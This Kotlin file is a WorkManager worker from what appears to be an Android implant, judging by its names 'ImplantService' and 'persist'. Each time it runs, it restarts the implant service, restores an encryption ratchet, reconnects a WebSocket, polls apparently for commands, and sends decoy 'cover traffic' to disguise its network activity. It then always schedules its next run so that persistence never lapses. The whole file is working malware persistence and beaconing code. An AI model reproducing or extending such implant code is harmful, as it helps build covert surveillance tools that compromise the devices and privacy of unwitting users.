package com.platform.agent.persist

import android.content.Context
import androidx.work.CoroutineWorker
import androidx.work.ListenableWorker.Result
import androidx.work.WorkerParameters
import com.platform.agent.core.RatchetStore
import com.platform.agent.crypto.Handshake
import com.platform.agent.net.CoverTraffic
import com.platform.agent.net.Poller
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import com.platform.agent.service.ServiceController

class KeepAliveWorker(
    appContext: Context,
    workerParams: WorkerParameters
) : CoroutineWorker(appContext, workerParams) {

    override suspend fun doWork(): Result {
        try {
            ServiceController.startService(applicationContext)
            val ratchet = ImplantService.instance?.currentRatchet()
                ?: RatchetStore.load(applicationContext)
                ?: Handshake.performIfNeeded(applicationContext)

            if (WsClient.current()?.isConnected() != true) {
                WsClient.current()?.reconnectNow()
            }
            val polled = Poller.pollOnce(applicationContext, ratchet)
            CoverTraffic.emitDecoyBurst(applicationContext, 1)
            // Report the poll outcome to WorkManager instead of always claiming success.
            return if (polled) Result.success() else Result.retry()
        } finally {
            // Re-queue the next link even when this run failed, so the chain never silently stops.
            WorkScheduler.enqueueNext(applicationContext)
        }
    }
}
